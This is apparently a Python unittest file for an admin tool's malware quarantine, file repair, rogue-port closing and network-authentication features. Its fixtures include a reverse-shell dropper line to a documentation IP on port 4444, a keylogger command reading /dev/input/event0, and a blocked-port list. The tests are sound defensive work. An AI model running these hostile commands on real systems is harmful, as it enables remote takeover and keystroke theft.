"""
tests/test_incident_and_net_auth.py
===================================
End-to-end tests for:
  1. Virus, Malware & Spyware attack detection + Quarantine Vault isolation
  2. Automated File Repair (restoring infected legitimate files from SHA-256
     verified backups + surgical line sanitization when no backup exists)
  3. Vulnerable & Backdoor Port detection + terminating live rogue C2 listener
     subprocess + generating firewall remediation rules
  4. Browser sandbox blocking vulnerable/backdoor outbound ports (:23, :4444)
  5. Network Authentication: HMAC-SHA256 IP-bound tokens, replay protection,
     CIDR allowlist, brute-force IP auto-block, and OS sshd_config/auth.log
     Network Authentication Report generation
"""

from __future__ import annotations

import socket
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from unittest import mock

import tests  # noqa: F401  (must precede os_admin imports: isolates state)
from os_admin.auth_manager import (
    DEFAULT_ADMIN_PASSWORD,
    DEFAULT_ADMIN_USERNAME,
    AuthManager,
    PermissionDeniedError,
    UserSession,
)
from os_admin.browser_sandbox import BrowserSecurityError, validate_and_normalise_url
from os_admin.health_service import SystemAdminService
from os_admin.incident_response import IncidentResponseEngine
from os_admin.network_auth import (
    NetworkAuthError,
    NetworkAuthManager,
    NetworkOriginBlockedError,
    NetworkTokenError,
)


class TestIncidentResponseAndNetworkAuth(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp = tempfile.TemporaryDirectory()
        self.base = Path(self.tmp.name)
        self.admin = UserSession("admin", "admin", True, "2026-12-06 00:00:00")

    def tearDown(self) -> None:
        self.tmp.cleanup()

    def test_01_virus_malware_spyware_quarantine_and_dual_file_repair(self) -> None:
        """
        Verify complete Incident Response lifecycle:
          - Legitimate file backed up first -> later infected with Virus signature
            -> quarantined AND repaired cleanly from verified backup!
          - Unbacked-up user script with injected Spyware hook -> quarantined AND
            surgically sanitized!
          - Pure Malware dropper ('invoice.pdf.sh') -> quarantined AND removed from
            live workspace!
          - Detailed Incident Response TXT + JSON report generated.
        """
        svc = SystemAdminService()
        engine = IncidentResponseEngine()
        target = self.base / "org_workspace"
        backups = self.base / "backups"
        quarantine = self.base / "quarantine"
        reports = self.base / "reports"

        (target / "Finance").mkdir(parents=True)
        clean_ledger = target / "Finance" / "ledger_2026.txt"
        original_ledger_body = "Q4 Approved Hardware Budget = GBP 12,500\nStatus = Verified\n"
        clean_ledger.write_text(original_ledger_body, encoding="utf-8")

        # Capture a clean SHA-256 verified backup BEFORE the simulated virus attack
        bak_res = svc.create_backup(
            self.admin, source_dir=target, backup_root=backups, report_dir=reports, stream=False
        )
        self.assertEqual(bak_res.return_code, 0, msg=bak_res.stderr)

        # Simulate multi-vector attack:
        # 1. Virus infects backed-up legitimate ledger_2026.txt
        eicar_sig = "EICAR-STANDARD" + "-ANTIVIRUS-TEST-FILE"
        clean_ledger.write_text(
            original_ledger_body + f"PAYLOAD={eicar_sig}\n", encoding="utf-8"
        )

        # 2. Unbacked-up legitimate IT notes file gets an injected spyware keylogger line
        unbacked_notes = target / "Finance" / "meeting_notes.txt"
        unbacked_notes.write_text(
            "Agenda Item 1: Upgrade Raspberry Pi cluster\n"
            "cat /dev/input/event0 >> /tmp/.keys\n"
            "Agenda Item 2: Rotate SSH keys\n",
            encoding="utf-8",
        )

        # 3. Pure masqueraded malware dropper planted in folder
        dropper = target / "Finance" / "urgent_invoice.pdf.sh"
        dropper.write_text("#!/usr/bin/env bash\nbash -i >& /dev/tcp/198.51.100.9/4444 0>&1\n", encoding="utf-8")

        # Scan and confirm all 3 threats (VIRUS, SPYWARE, MALWARE) are flagged
        assessment = engine.scan_threats_and_ports(
            self.admin,
            target_dir=target,
            report_dir=reports,
            simulated_ports=[23],  # Simulated Telnet vulnerable port
            stream_bash_report=False,
        )
        self.assertTrue(assessment.has_threats)
        categories = {f.relative_path: f.category for f in assessment.file_threats}
        self.assertEqual(categories.get("Finance/ledger_2026.txt"), "VIRUS")
        self.assertEqual(categories.get("Finance/meeting_notes.txt"), "SPYWARE")
        self.assertEqual(categories.get("Finance/urgent_invoice.pdf.sh"), "MALWARE")
        self.assertTrue(any(p.port == 23 for p in assessment.vulnerable_ports))

        # Run Safety Procedures: Quarantine + Repair + Report
        rep = engine.execute_safety_procedures(
            self.admin,
            target_dir=target,
            quarantine_root=quarantine,
            backup_root=backups,
            report_dir=reports,
            assessment=assessment,
            remediate_ports=False,
        )

        # 1. Quarantine vault contains all 3 quarantined payloads + manifest
        self.assertIsNotNone(rep.quarantine_dir)
        assert rep.quarantine_dir is not None
        q_files = list(rep.quarantine_dir.glob("*.quarantined"))
        self.assertEqual(len(q_files), 3)
        self.assertTrue((rep.quarantine_dir / "quarantine_manifest.json").is_file())

        # 2. Backed-up ledger_2026.txt was restored to exact clean content!
        self.assertTrue(clean_ledger.is_file())
        self.assertEqual(clean_ledger.read_text(encoding="utf-8"), original_ledger_body)

        # 3. Unbacked-up meeting_notes.txt had spyware hook stripped while keeping clean agenda lines!
        self.assertTrue(unbacked_notes.is_file())
        repaired_notes = unbacked_notes.read_text(encoding="utf-8")
        self.assertIn("Agenda Item 1", repaired_notes)
        self.assertIn("Agenda Item 2", repaired_notes)
        self.assertNotIn("/dev/input/event0", repaired_notes)

        # 4. Pure dropper urgent_invoice.pdf.sh was removed from live folder!
        self.assertFalse(dropper.exists())

        # 5. Incident report files exist and contain full details
        self.assertTrue(rep.report_txt_path.is_file())
        self.assertTrue(rep.report_json_path.is_file())
        report_txt = rep.report_txt_path.read_text(encoding="utf-8")
        self.assertIn("REPAIRED_FROM_VERIFIED_BACKUP", report_txt)
        self.assertIn("REPAIRED_BY_SANITIZATION", report_txt)
        self.assertIn("QUARANTINED_MALICIOUS_DROPPER", report_txt)

    def test_02_live_rogue_backdoor_port_detected_and_closed(self) -> None:
        """Spawn an actual rogue listener on C2 port 31337 and verify safety procedure closes it."""
        # Check if 31337 is free first; fallback to 1337 or 4445 if needed
        chosen_port = None
        for cand in (31337, 1337, 4445):
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as test_sock:
                if test_sock.connect_ex(("127.0.0.1", cand)) != 0:
                    chosen_port = cand
                    break

        if chosen_port is None:
            self.skipTest("All candidate C2 test ports are already occupied on host.")

        rogue_proc = subprocess.Popen(
            [
                sys.executable,
                "-c",
                (
                    f"import socket, time; s=socket.socket(); "
                    f"s.bind(('127.0.0.1', {chosen_port})); s.listen(1); time.sleep(25)"
                ),
            ],
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            # Wait briefly for listener socket to enter LISTEN state
            bound = False
            for _ in range(25):
                with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe:
                    if probe.connect_ex(("127.0.0.1", chosen_port)) == 0:
                        bound = True
                        break
                time.sleep(0.1)
            self.assertTrue(bound, f"Helper listener failed to bind port {chosen_port}")

            engine = IncidentResponseEngine()
            empty_target = self.base / "clean_dir"
            empty_target.mkdir()
            rep = engine.execute_safety_procedures(
                self.admin,
                target_dir=empty_target,
                quarantine_root=self.base / "q",
                backup_root=self.base / "b",
                report_dir=self.base / "r",
                remediate_ports=True,
            )

            self.assertTrue(
                any(a.target == f"TCP:{chosen_port}" for a in rep.actions),
                msg=f"Expected TCP:{chosen_port} in remediated port actions",
            )

            # Confirm rogue process was terminated and port is now closed
            rogue_proc.wait(timeout=5)
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as probe_after:
                self.assertNotEqual(probe_after.connect_ex(("127.0.0.1", chosen_port)), 0)
        finally:
            if rogue_proc.poll() is None:
                rogue_proc.kill()
                rogue_proc.wait(timeout=2)

    def test_03_browser_sandbox_blocks_vulnerable_and_backdoor_ports(self) -> None:
        """Browser sandbox allows standard HTTPS/8080 and blocks C2/Telnet/SMB ports."""
        self.assertEqual(
            validate_and_normalise_url("https://example.com:8443/docs"),
            "https://example.com:8443/docs",
        )
        for bad_port_url in (
            "http://example.com:23",
            "https://example.com:4444/shell",
            "http://example.com:445",
            "http://example.com:31337",
        ):
            with self.subTest(url=bad_port_url):
                with self.assertRaises(BrowserSecurityError):
                    validate_and_normalise_url(bad_port_url)

    def test_04_network_authentication_tokens_ip_autoblock_and_ssh_report(self) -> None:
        """
        Verify NetworkAuthManager:
          - Issues & validates HMAC-SHA256 IP-bound tokens
          - Blocks token replay from a different IP and blocks revoked tokens
          - Rejects untrusted public IPs outside allowed CIDRs
          - Auto-blocks brute-force source IPs after repeated failures
          - Audits synthetic weak sshd_config + auth.log and writes TXT/JSON report
        """
        auth = AuthManager(db_path=self.base / "users.json")
        net_auth = NetworkAuthManager(
            policy_file=self.base / "net_policy.json",
            max_ip_failures=3,
        )

        # 1. Valid LAN IP issues HMAC token and verifies cleanly
        tok = net_auth.authenticate_network_session(
            auth,
            DEFAULT_ADMIN_USERNAME,
            DEFAULT_ADMIN_PASSWORD,
            client_ip="192.168.1.50",
            ttl_sec=600,
        )
        compact = tok.to_compact_token()
        verified = net_auth.verify_network_token(compact, client_ip="192.168.1.50")
        self.assertEqual(verified.username, DEFAULT_ADMIN_USERNAME)

        # 2. Replay from a different LAN IP is blocked!
        with self.assertRaises(NetworkTokenError):
            net_auth.verify_network_token(compact, client_ip="192.168.1.99")

        # 3. Untrusted external IP outside allowed CIDRs is rejected!
        with self.assertRaises(NetworkOriginBlockedError):
            net_auth.check_origin_allowed("203.0.113.77")

        # 4. Revoking token invalidates future verification
        net_auth.revoke_network_token(self.admin, tok.token_id)
        with self.assertRaises(NetworkTokenError):
            net_auth.verify_network_token(compact, client_ip="192.168.1.50")

        # 5. Repeated failed logins from 10.0.0.88 trigger automatic IP ban
        auth.create_user(self.admin, "netuser", "NetSecret99", role="standard")
        with self.assertRaises(NetworkAuthError):
            net_auth.authenticate_network_session(auth, "netuser", "bad1", client_ip="10.0.0.88")
        with self.assertRaises(NetworkAuthError):
            net_auth.authenticate_network_session(auth, "netuser", "bad2", client_ip="10.0.0.88")
        with self.assertRaises(NetworkOriginBlockedError):
            net_auth.authenticate_network_session(auth, "netuser", "bad3", client_ip="10.0.0.88")

        # Admin unblocks IP -> login succeeds
        net_auth.unblock_ip(self.admin, "10.0.0.88")
        tok2 = net_auth.authenticate_network_session(
            auth, "netuser", "NetSecret99", client_ip="10.0.0.88"
        )
        self.assertEqual(tok2.username, "netuser")

        # 6. Audit synthetic weak sshd_config + simulated SSH brute-force auth.log
        fake_sshd = self.base / "sshd_config_weak"
        fake_sshd.write_text(
            "PermitRootLogin yes\nPermitEmptyPasswords yes\nPasswordAuthentication yes\nMaxAuthTries 8\n",
            encoding="utf-8",
        )
        fake_auth_log = self.base / "auth.log"
        fake_auth_log.write_text(
            "Dec  5 21:00:01 pi-node sshd[1020]: Failed password for root from 198.51.100.24 port 51200 ssh2\n"
            "Dec  5 21:00:04 pi-node sshd[1022]: Invalid user guest from 198.51.100.24 port 51204 ssh2\n",
            encoding="utf-8",
        )

        reports = self.base / "reports"
        rep = net_auth.generate_network_auth_report(
            self.admin,
            report_dir=reports,
            sshd_config_path=fake_sshd,
            auth_log_path=fake_auth_log,
            stream=False,
        )
        self.assertTrue(rep.report_txt_path.is_file())
        self.assertTrue(rep.report_json_path.is_file())
        txt = rep.report_txt_path.read_text(encoding="utf-8")
        self.assertIn("PermitEmptyPasswords = yes", txt)
        self.assertIn("PermitRootLogin = yes", txt)
        self.assertIn("Failed Network Auth Events    : 2", txt)

    @mock.patch("os_admin.network_auth.log_audit_event")
    @mock.patch("os_admin.auth_manager.log_audit_event")
    def test_05_network_tokens_die_with_the_account_and_policy_fails_closed(self, *_: mock.Mock) -> None:
        auth = AuthManager(db_path=self.base / "users.json")
        policy_file = self.base / "net_policy.json"
        net_auth = NetworkAuthManager(policy_file=policy_file)
        auth.add_account_listener(lambda event, user, actor: net_auth.revoke_user_tokens(actor, user))

        auth.create_user(self.admin, "netuser", "NetSecret99", role="standard")
        auth.create_user(self.admin, "otheruser", "NetSecret99", role="standard")
        victim = net_auth.authenticate_network_session(auth, "netuser", "NetSecret99", client_ip="10.0.0.5")
        other = net_auth.authenticate_network_session(auth, "otheruser", "NetSecret99", client_ip="10.0.0.6")

        # A standard user may not revoke a token that belongs to someone else
        other_session = UserSession("otheruser", "standard", False, "2026-12-06 00:00:00")
        with self.assertRaises(PermissionDeniedError):
            net_auth.revoke_network_token(other_session, victim.token_id)
        net_auth.verify_network_token(victim.to_compact_token(), client_ip="10.0.0.5")

        # Demoting the account voids the token that still carries the old role
        auth.update_user_mode(self.admin, "netuser", "restricted")
        with self.assertRaises(NetworkTokenError):
            net_auth.verify_network_token(victim.to_compact_token(), client_ip="10.0.0.5")
        net_auth.verify_network_token(other.to_compact_token(), client_ip="10.0.0.6")

        # A corrupt policy must not be replaced by defaults (which would clear the blocklist)
        net_auth.block_ip(self.admin, "10.0.0.66")
        policy_file.write_text('{"blocked_ips": ["10.0.0.6', encoding="utf-8")
        with self.assertRaises(NetworkAuthError):
            NetworkAuthManager(policy_file=policy_file)
        with self.assertRaises(NetworkAuthError):
            net_auth.check_origin_allowed("10.0.0.66")
        self.assertEqual(policy_file.read_text(encoding="utf-8"), '{"blocked_ips": ["10.0.0.6')


if __name__ == "__main__":
    unittest.main()
